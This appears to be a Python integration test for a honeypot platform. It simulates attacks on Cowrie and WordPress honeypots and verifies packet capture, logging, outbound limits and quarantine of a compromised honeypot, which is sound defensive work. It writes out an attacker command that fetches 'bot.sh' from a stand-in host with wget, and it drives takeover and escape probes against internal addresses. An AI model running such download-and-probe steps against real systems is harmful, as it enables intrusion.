"""Attacks from the Internet, what the sensors record of them, and attackers who control a honeypot."""
import calendar
import concurrent.futures
import ipaddress
import json
import re
import time

from common import (EXPERIMENTS, PYTHON, SENSORS, active, definition, events, expect, helm, holoscope, inside, kubectl, now, on_sensors, pods,  # noqa: F401
                    program, quick, session, ssh, start_servers, status, together, wait_for)

LINK = {"sensor-1": "site1", "sensor-2": "site2"}                 # interface of the machine "internet"
OWN = {"sensor-1": "198.18.3.2", "sensor-2": "198.51.100.2"}      # address of the sensor
SOURCE = {"sensor-1": "203.0.113.64", "sensor-2": "198.51.100.104"}  # outbound connections of "ssh"
CAPTURED = {"sensor-1": ["203.0.113.0/24"], "sensor-2": ["198.51.100.64/26"]}
CONTROLLER = "198.18.1.10"
SCRIPT = 77  # bytes of the answer for /bot.sh


def check_attack(a):
    expect("ARP answered for every captured address", a["arp_answered"] == a["arp_expected"],
           f"{a['arp_answered']}/{a['arp_expected']}, median {a['arp_median_ms']} ms")
    expect("address of another machine not claimed", not a["arp_excluded_address_claimed"], a["arp_excluded_address_claimed"])
    expect("WordPress on all its addresses", a["web"] == {"HTTP/1.1 200 OK": 56}, a["web"])
    expect("WordPress over TLS", a["web_tls"] == {"HTTP/1.1 200 OK": 7}, a["web_tls"])
    expect("Cowrie on all its addresses", a["ssh"] == {"SSH-2.0-": 32} and a["telnet"] == {"true": 4}, {**a["ssh"], "telnet": a["telnet"]})
    expect("responder on every port", a["responder"] == {"closed without data": a["responder_connections"]},
           f"{a['responder']} of {a['responder_connections']}")
    # The one packet that a machine with the address itself would answer: a SYN to an open port with a TTL of 1.
    expect("silent addresses and closed ports give no answer", a["silent_answers"] == {"203.0.113.3 TCP SA": 1, "198.51.100.119 TCP SA": 1},
           f"{a['silent_probes']} probes, answers: {a['silent_answers']}, from the open ports")
    expect("no port of a sensor is reachable from outside", set(a["sensor_ports"].values()) == {"TimeoutError"}, a["sensor_ports"])


def is_captured(sensor, address):
    a = ipaddress.ip_address(address)
    return any(a in ipaddress.ip_network(n) for n in CAPTURED[sensor]) and address != "198.51.100.70"


def check_capture(sensor, reference, capture):
    """Compare the capture of a sensor with all packets that the machine "internet" saw on the same network."""
    expected = {f: n for f, n in reference.items() if f != "not IPv4" and any(is_captured(sensor, a) for a in f.split()[::2][:2])}
    other = {f: n for f, n in reference.items() if f not in expected}
    control = sum(n for f, n in other.items() if CONTROLLER in f.split())
    own = sum(n for f, n in other.items() if OWN[sensor] in f.split() and CONTROLLER not in f.split())
    unwanted = {f: n for f, n in capture.items() if f not in expected}
    missing = {f: (n, capture.get(f, 0)) for f, n in expected.items() if capture.get(f) != n}
    expect(f"{sensor}: control traffic was on the network", control > 20_000_000 and own > 0,
           f"{control} bytes of the control network, {own} bytes of the sensor itself")
    expect(f"{sensor}: the capture has no control traffic and none of the sensor", not unwanted, f"{len(unwanted)} flows {list(unwanted)[:3]}")
    expect(f"{sensor}: the capture has every packet of the captured addresses", not missing and len(expected) > 100,
           f"{len(expected)} flows, {sum(expected.values())} bytes, {len(missing)} differ {list(missing.items())[:3]}")
    fetched = [f for f in capture if f.startswith(f"192.88.99.10 80 {SOURCE[sensor]} ")]
    expect(f"{sensor}: the capture has the download of the attacker", bool(fetched), fetched)


def epoch(stamp):
    """Seconds of a time in one of the two ISO 8601 forms: 2026-01-31T10:00:00Z, 20260131T100000Z."""
    return calendar.timegm(time.strptime(stamp.replace("-", "").replace(":", ""), "%Y%m%dT%H%M%SZ"))


def recorded(sensor, name):
    """Flows of the files of a recording that were finished since the last marker."""
    return json.loads(ssh(sensor, "cat > /tmp/flows.py; sudo find /var/lib/holoscope/capture/ready -newer /tmp/marker "
                                  f"-name '{name}-*' -print0 | sudo xargs -0 python3 /tmp/flows.py", program("flows.py")))


def with_capture(function):
    """Run a function while all machines capture. Return its result and {sensor: (flows at "internet", flows at the sensor)}."""
    ssh("internet", "sudo systemctl stop reference-site1 reference-site2 2>/dev/null; sudo rm -f /tmp/site1.pcap /tmp/site2.pcap")
    ssh("internet", " ".join(f"sudo systemd-run -q --collect --unit=reference-{i} tcpdump -U -i {i} -s 100 -B 65536 -Z root -w /tmp/{i}.pcap ip;"
                             for i in LINK.values()) + "until sudo test -s /tmp/site1.pcap && sudo test -s /tmp/site2.pcap; do sleep 0.1; done")
    on_sensors(lambda s: ssh(s, "touch /tmp/marker; sudo systemctl restart holoscope-capture; sleep 2"))
    result = function()
    time.sleep(1)
    on_sensors(lambda s: ssh(s, "sudo systemctl restart holoscope-capture"))
    ssh("internet", "sudo systemctl stop reference-site1 reference-site2")
    return result, on_sensors(lambda s: together(
        lambda: json.loads(ssh("internet", f"sudo python3 - /tmp/{LINK[s]}.pcap", program("flows.py"))), lambda: recorded(s, "traffic")))


def traffic():
    """Attacks, attackers in Cowrie, 20 MB from the controller, and the sensors themselves, all at the same time."""
    count = "import sys; print(sum(map(len, iter(lambda: sys.stdin.buffer.read(65536), b''))))"
    attacks, controller, login, own = together(
        lambda: json.loads(ssh("internet", "sudo timeout 80 python3 - 1", program("attack.py"))),
        lambda: on_sensors(lambda s: ssh("controller", f"head -c 20000000 /dev/zero | sudo k3s kubectl -n {s} exec -i ds/ssh -- {PYTHON} -c \"{count}\"")),
        lambda: on_sensors(lambda s: session(SOURCE[s], "cd /tmp; wget http://payload.example/bot.sh; cat bot.sh; uname -a")),
        lambda: on_sensors(lambda s: ssh(s, "curl -s http://198.51.100.1:5201/bot.sh")))
    return attacks, controller, login, own


def check_account(sensor, start):
    """The sensor states itself what it has not stored."""
    accounts = [a for a in events(sensor, start, "capture-account", source="capture") if "former" not in a]
    stalled = events(sensor, start, "capture-stalled", "events-not-stored", source="capture")
    expect(f"{sensor}: the packet recorder has not stalled, and the events of the capture are stored", not stalled, stalled[:2])
    a = max(accounts, key=lambda x: x["received"])
    expect(f"{sensor}: its account misses no packet of the captured addresses", a["received"] > 300 and a["missing_in"] == 0,
           f"{a['received']} received, {a['stored']} stored; {a['sent']} sent, {a['stored_out']} stored")
    left = a["left_out"]
    expect(f"{sensor}: its account counts traffic that is left out on purpose", left["control_in"]["bytes"] > 1_000_000 and left["sensor_in"]["packets"] > 0,
           {k: v["bytes"] for k, v in left.items()})
    files = events(sensor, start, "capture-file", source="capture")
    ages = [epoch(e["@timestamp"]) - epoch(e["file"].split("-")[1].split(".")[0]) for e in files]
    expect(f"{sensor}: file names state the time of the first packet", len(files) >= 2 and all(0 <= a <= 3700 for a in ages),
           f"{len(files)} files, begun {min(ages):.0f} to {max(ages):.0f} s before their end")


def check_logs(start, a):
    logs = {n: "\n".join(kubectl(f"-n {s} logs ds/{n} --since-time={start}") for s in SENSORS) for n in ("web", "scan", "ssh")}
    web, scan = ([json.loads(line) for line in logs[n].splitlines() if line.startswith("{")] for n in ("web", "scan"))
    sources = {x["source_ip"].rsplit(".", 1)[0] for x in web + scan}
    expect("the logs have the real client addresses", sources == {"192.0.2"}, f"{len(web)} + {len(scan)} events from {sources}")
    expect("the responder logs the first message", sum(x.get("data", "").startswith("probe ") for x in scan) == a["responder_connections"],
           f"{len(scan)} events")
    clients = set(re.findall(r"New connection: ([0-9.]+):", logs["ssh"]))
    expect("Cowrie logs the real client addresses", clients and all(c.startswith("192.0.2.") for c in clients), f"{len(clients)} clients")
    return logs["ssh"]


def check_outbound(start):
    """An attacker controls Cowrie itself. Every brake acts in the kernel. The agent closes a server that the honeypot
    insists on, and the whole access after a scan."""
    log = len(ssh("internet", "cat /tmp/servers.log").splitlines())
    r = inside("sensor-1", "ssh", "takeover.py", "fetch", "fetch-big", "upload", "blocked-port")
    expect("outbound: a file arrives", r["fetch"] == SCRIPT, f"{r['fetch']} bytes")
    expect("outbound: a download ends at 16 MiB", 15_000_000 < r["fetch-big"] < 24_000_000, f"{r['fetch-big']} of 40000000 bytes")
    expect("outbound: port 22 of another machine is closed", not r["blocked-port"], r["blocked-port"])
    time.sleep(6)
    received = [json.loads(line).get("received") for line in ssh("internet", "cat /tmp/servers.log").splitlines()[log:]]
    received = [n for n in received if n is not None]
    expect("outbound: a connection carries 16 KiB out", received and 0 < max(received) <= 16384, f"{received} of 200000 bytes")
    r = inside("sensor-1", "ssh", "takeover.py", "insist")
    seconds = wait_for("closed destination", lambda: status("sensor-1")["ssh"]["closed_destinations"])
    found = events("sensor-1", start, "destination-closed")
    expect("outbound: a server that the honeypot insists on is closed alone", seconds is not None and
           [e["destination"] for e in found] == ["192.88.99.11"] and status("sensor-1")["ssh"]["outbound"] == "open",
           f"{r['insist']} of 100 connections, {found}")
    time.sleep(6)  # the budget of new connections fills again
    r = inside("sensor-1", "ssh", "takeover.py", "insisted", "fetch")
    expect("outbound: the closed server is refused, and another one answers", not r["insisted"] and r["fetch"] == SCRIPT, r)
    r = inside("sensor-1", "ssh", "takeover.py", "scan")
    expect("outbound: a scan reaches few addresses", r["scan"] <= 14, f"{r['scan']} of 110")
    seconds = wait_for("closure", lambda: status("sensor-1")["ssh"]["outbound"] == "closed")
    found = events("sensor-1", start, "closed")
    expect("the agent closes the outbound access after the scan", seconds is not None and len(found) == 1, found)
    expect("a closed honeypot fetches nothing and still answers", inside("sensor-1", "ssh", "takeover.py", "fetch")["fetch"] is None and
           "Linux" in session(SOURCE["sensor-1"], "uname -a"), status("sensor-1")["ssh"]["closed_until"])
    expect("the other sensor keeps its access", inside("sensor-2", "ssh", "takeover.py", "fetch")["fetch"] == SCRIPT)
    r = inside("sensor-2", "ssh", "takeover.py", "internal", "other-sensor")
    wait_for("refusal", lambda: [e for e in events("sensor-2", start, "refused") if e["honeypot"] == "ssh" and e["internal"]])
    found = [e for e in events("sensor-2", start, "refused") if e["honeypot"] == "ssh" and e["internal"]]
    expect("outbound: an internal address is refused and recorded, without a quarantine",
           not r["internal"] and found and status("sensor-2")["ssh"]["quarantined"] == "", found[:1])
    expect("outbound: a captured address of another sensor answers", r["other-sensor"], r["other-sensor"])
    expect("the honeypot keeps its access after both", inside("sensor-2", "ssh", "takeover.py", "fetch")["fetch"] == SCRIPT)
    holoscope("sensor-1", "release ssh")
    wait_for("release", lambda: status("sensor-1")["ssh"]["outbound"] == "open")
    time.sleep(4)
    expect("a person opens it again", inside("sensor-1", "ssh", "takeover.py", "fetch")["fetch"] == SCRIPT)


def check_takeover():
    """"probe" has the image of Cowrie and no outbound access. Any connection it opens means a takeover."""
    present = pods()
    own, web = present["sensor-2", "probe"][0][1], present["sensor-2", "web"][0][1]
    other = present["sensor-1", "web"][0][1]
    bridge = own.rsplit(".", 1)[0] + ".1"
    targets = [f"{web}:8080", "198.51.100.2:22", "198.51.100.2:10250", f"{bridge}:22", "10.99.0.1:6443", "10.99.0.3:22",
               "198.51.100.1:5201", "198.51.100.1:53", "198.51.100.1:53/udp", "192.88.99.10:80"]
    control = json.loads(ssh("sensor-2", f"python3 - {' '.join(targets)}", program("escape.py")))
    expect("control: the same destinations answer the sensor itself", set(control.values()) == {"OPEN"}, control)
    targets += [f"{other}:8080", "10.43.0.1:443", "10.99.0.1:22", "10.99.0.2:22"]
    before = quick("198.51.100.120:22")
    e = inside("sensor-2", "probe", "escape.py", *targets)
    expect("a honeypot without outbound access opens no connection", "OPEN" not in e.values() and len(e) == len(targets), e)
    seconds = wait_for("quarantine", lambda: status("sensor-2")["probe"]["quarantined"] != "")
    time.sleep(4)
    after = quick("198.51.100.120:22", "198.51.100.104:22", "198.51.100.112:80", "198.51.100.66:4444")
    expect("the agent quarantines it, and only it", seconds is not None and before == ["open"] and after == ["silent", "open", "open", "open"],
           f"{status('sensor-2')['probe']['quarantined']}; {before} -> {after}")
    shown = kubectl("get experiment probe -n sensor-2 --no-headers")
    expect("the cluster shows the quarantine", "Quarantined" in shown, shown)


def check_dropped(sensor, start, wanted):
    """Every packet that a rule has dropped is recorded with the name of the rule, and counted in an event."""
    ssh(sensor, "sudo systemctl restart holoscope-capture")
    stored = {}
    for flow, n in recorded(sensor, "dropped").items():
        rule = flow.split()[0]
        stored[rule] = stored.get(rule, 0) + n
    # The agent counts the drops of a round in the next one: the last packets of the recording can wait for a round.
    for _ in range(5):
        counted = {}
        for e in events(sensor, start, "dropped"):
            counted[e["rule"]] = counted.get(e["rule"], 0) + e["packets"]
        if all(counted.get(r, 0) >= n for r, n in stored.items()):
            break
        time.sleep(3)
    expect(f"{sensor}: dropped packets are recorded with their rule", wanted <= set(stored), stored)
    expect(f"{sensor}: dropped packets are counted in events", wanted <= set(counted) and all(counted.get(r, 0) >= n for r, n in stored.items()), counted)


def check_replaced_pod():
    before = pods("scan")
    kubectl("delete pod -A -l holoscope.io/experiment=scan --wait=false")
    wait_for("new pods", lambda: set(pods("scan")) == set(before) and not {p for v in before.values() for p in v} & {p for v in pods("scan").values() for p in v})
    active(["scan"])
    answers = quick("203.0.113.98:4444", "198.51.100.66:4444")
    expect("the addresses follow a replaced pod", answers == ["open"] * 2, answers)


def run():
    start_servers()
    begin = now()
    on_sensors(lambda s: [holoscope(s, f"release {n}") for n in EXPERIMENTS if s in EXPERIMENTS[n]])
    active()
    time.sleep(4)
    (a, controller, login, own), captures = with_capture(traffic)
    check_attack(a)
    expect("the controller reaches both sensors", set(controller.values()) == {"20000000"}, controller)
    cowrie = check_logs(begin, a)
    expect("attackers download a file in Cowrie", all("echo lab" in x for x in login.values()) and "Downloaded URL" in cowrie, [x[-60:] for x in login.values()])
    served = [json.loads(line) for line in ssh("internet", "cat /tmp/servers.log").splitlines()]
    expect("the downloads come from captured addresses", {x["client"] for x in served if x.get("path") == "/bot.sh"} == {*SOURCE.values(), *OWN.values()}
           and all("echo lab" in x for x in own.values()), [x for x in served if x.get("path")])
    for s, (reference, capture) in captures.items():
        check_capture(s, reference, capture)
        check_account(s, begin)

    on_sensors(lambda s: ssh(s, "touch /tmp/marker"))
    together(*(lambda a=a: quick(f"{a}:22") for a in OWN.values()))
    with concurrent.futures.ThreadPoolExecutor() as pool:
        for check in (pool.submit(check_outbound, begin), pool.submit(check_takeover)):
            check.result()
    together(lambda: check_dropped("sensor-1", begin, {"sensor_port", "outbound_blockedPorts", "outbound_newPerMinute", "outbound_receivedPerConnection",
                                                       "outbound_bytesPerConnection"}),
             lambda: check_dropped("sensor-2", begin, {"sensor_port", "denied", "quarantined_inbound"}))
    check_replaced_pod()
    holoscope("sensor-2", "release probe")
    expect("a person ends the quarantine", wait_for("release", lambda: quick("198.51.100.120:22") == ["open"]) is not None)
    errors = [e for s in SENSORS for e in events(s, begin, "agent-error", "refused-experiment", "event-not-stored", "events-not-stored", "status-not-written")]
    expect("the agents report no error", not errors, errors[:3])
